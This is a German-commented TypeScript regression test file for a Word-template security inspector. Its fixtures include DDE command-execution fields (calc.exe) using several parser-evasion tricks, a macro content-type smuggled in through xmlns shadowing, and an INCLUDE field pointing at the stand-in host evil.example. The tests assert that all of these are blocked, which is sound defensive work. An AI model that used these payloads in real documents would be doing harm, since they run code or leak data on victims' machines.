// SPDX-License-Identifier: AGPL-3.0-only
// Copyright (C) 2026 Orvelia
// Regressionstests (Unit) für Befunde aus Security-, Technik- und UI-Audit (Runde 8, 2026-12-29).
import { test } from "node:test";
import assert from "node:assert/strict";
import { inspectWordTemplate } from "../lib/meetings/word-template";
import { unzipOffice, zip } from "../lib/zip";
import { wordTemplateFixture } from "./word-template-fixture";

function withDocumentBodyPrefix(fragment: string, extraAttrs = ""): Buffer {
  const base = unzipOffice(wordTemplateFixture());
  return zip(
    base.map((f) => {
      if (f.name !== "word/document.xml") return f;
      let xml = f.data.toString("utf8");
      if (extraAttrs) xml = xml.replace("<w:document ", `<w:document ${extraAttrs} `);
      xml = xml.replace("<w:body>", `<w:body>${fragment}`);
      return { ...f, data: Buffer.from(xml) };
    }),
  );
}

test("R8-SEC-01 & R8-SEC-02: xmlns:*-Shadowing und Standard-OPC-Percent-Encoding (%20) werden sauber abgefangen", () => {
  const base = unzipOffice(wordTemplateFixture());
  const evilHeader = Buffer.from(
    `<?xml version="1.0" encoding="UTF-8"?>` +
      `<w:hdr xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">` +
      `<w:p><w:fldSimple w:instr="DDEAUTO calc.exe"><w:r><w:t>x</w:t></w:r></w:fldSimple></w:p>` +
      `</w:hdr>`,
  );

  // 1) xmlns:ContentType Shadowing auf [Content_Types].xml <Override>
  const xmlnsMacro = zip(
    base.map((f) =>
      f.name === "[Content_Types].xml"
        ? {
            ...f,
            data: Buffer.from(
              f.data
                .toString("utf8")
                .replace(
                  'PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.template.main+xml"',
                  'xmlns:ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.template.main+xml" PartName="/word/document.xml" ContentType="application/vnd.ms-word.document.macroEnabled.12"',
                ),
            ),
          }
        : f,
    ),
  );
  assert.ok(
    unzipOffice(xmlnsMacro).find((f) => f.name === "[Content_Types].xml")!.data.toString("utf8").includes("macroEnabled.12"),
  );
  assert.throws(() => inspectWordTemplate(xmlnsMacro), /Makros|Vorlage/i);

  const xmlnsHiddenXml = zip([
    ...base.map((f) =>
      f.name === "[Content_Types].xml"
        ? {
            ...f,
            data: Buffer.from(
              f.data
                .toString("utf8")
                .replace(
                  "</Types>",
                  `<Override xmlns:ContentType="urn:safe" PartName="/word/header1.bin" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.header+xml"/></Types>`,
                ),
            ),
          }
        : f,
    ),
    { name: "word/header1.bin", data: evilHeader },
  ]);
  assert.throws(() => inspectWordTemplate(xmlnsHiddenXml), /Vorlage|Inhalte/i);

  // 2) Standard-OPC-Percent-Encoding (%20 in sowohl PartName als auch ZIP-Eintrag)
  const percentEncoded = zip([
    ...base.map((f) =>
      f.name === "[Content_Types].xml"
        ? {
            ...f,
            data: Buffer.from(
              f.data
                .toString("utf8")
                .replace(
                  "</Types>",
                  `<Override PartName="/word/header%201.bin" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.header+xml"/></Types>`,
                ),
            ),
          }
        : f,
    ),
    { name: "word/header%201.bin", data: evilHeader },
  ]);
  assert.throws(() => inspectWordTemplate(percentEncoded), /Vorlage|Inhalte/i);
});

test("R8-SEC-03, R8-SEC-04 & R8-SEC-05: Unpräfigierte Feldattribute, unbekannte/nicht-Inhalts-Container (ruby, fldChar-Kinder, instrText-Kinder, unknown) und INCLUDE/CONTROL/MACROBUTTON werden geblockt", () => {
  for (const xml of [
    // R8-SEC-03: Unpräfigiertes fldCharType="separate"
    `<w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText>DD</w:instrText></w:r><w:r><w:fldChar fldCharType="separate"/></w:r><w:r><w:instrText>EAUTO calc.exe</w:instrText></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>`,
    // R8-SEC-04: Kinder innerhalb fldChar / instrText / t / ruby / sdtEndPr / unknown
    `<w:p><w:r><w:fldChar w:fldCharType="begin"><w:instrText>SAFE </w:instrText></w:fldChar></w:r><w:r><w:instrText>DDEAUTO calc.exe</w:instrText></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>`,
    `<w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText>DD<w:fldChar w:fldCharType="separate"/></w:instrText></w:r><w:r><w:instrText>EAUTO calc.exe</w:instrText></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>`,
    `<w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText>DD</w:instrText></w:r><w:r><w:ruby><w:rubyPr/><w:rt><w:r><w:fldChar w:fldCharType="separate"/></w:r></w:rt><w:rubyBase><w:r><w:t>x</w:t></w:r></w:rubyBase></w:ruby></w:r><w:r><w:instrText>EAUTO calc.exe</w:instrText></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>`,
    `<w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText>DD</w:instrText></w:r><w:unknown><w:r><w:fldChar w:fldCharType="separate"/></w:r></w:unknown><w:r><w:instrText>EAUTO calc.exe</w:instrText></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>`,
    // R8-SEC-05: INCLUDE, CONTROL, MACROBUTTON
    `<w:p><w:fldSimple w:instr="INCLUDE \\\\evil.example\\share\\x.doc"><w:r><w:t>x</w:t></w:r></w:fldSimple></w:p>`,
    `<w:p><w:fldSimple w:instr="CONTROL Forms.CommandButton.1 \\s"><w:r><w:t>x</w:t></w:r></w:fldSimple></w:p>`,
    `<w:p><w:fldSimple w:instr="MACROBUTTON RunEvil Klick"><w:r><w:t>x</w:t></w:r></w:fldSimple></w:p>`,
  ]) {
    assert.throws(() => inspectWordTemplate(withDocumentBodyPrefix(xml)), /Vorlage|Inhalte/i, `erwartet geblockt: ${xml}`);
  }
});

test("R8-BUG-01: Legitime SVG- (<use href xlink:href/>), VML- (<v:imagedata id r:id/>) und <w:del><w:r><mc:AlternateContent>-Vorlagen bleiben erlaubt", () => {
  const base = unzipOffice(wordTemplateFixture());
  const svgBytes = Buffer.from(
    `<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink"><defs><rect id="a" width="10" height="10"/></defs><use href="#a" xlink:href="#a"/></svg>`,
  );
  const validDoc = zip([
    ...base.map((f) => {
      if (f.name === "[Content_Types].xml") {
        return {
          ...f,
          data: Buffer.from(f.data.toString("utf8").replace("</Types>", `<Default Extension="svg" ContentType="image/svg+xml"/></Types>`)),
        };
      }
      if (f.name === "word/document.xml") {
        return {
          ...f,
          data: Buffer.from(
            f.data
              .toString("utf8")
              .replace(
                "<w:document ",
                `<w:document xmlns:mc="http://schemas.openxmlformats.org/markup-compatibility/2006" xmlns:v="urn:schemas-microsoft-com:vml" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships" `,
              )
              .replace(
                "<w:body>",
                `<w:body>` +
                  `<w:p><w:r><w:pict><v:shape><v:imagedata id="img1" r:id="rId1"/></v:shape></w:pict></w:r></w:p>` +
                  `<w:p><w:del w:id="1" w:author="a"><w:r><mc:AlternateContent><mc:Choice Requires="v"><w:t>bild</w:t></mc:Choice><mc:Fallback><w:t>alt</w:t></mc:Fallback></mc:AlternateContent></w:r></w:del></w:p>`,
              ),
          ),
        };
      }
      return f;
    }),
    { name: "word/media/image1.svg", data: svgBytes },
  ]);
  assert.doesNotThrow(() => inspectWordTemplate(validDoc));
});
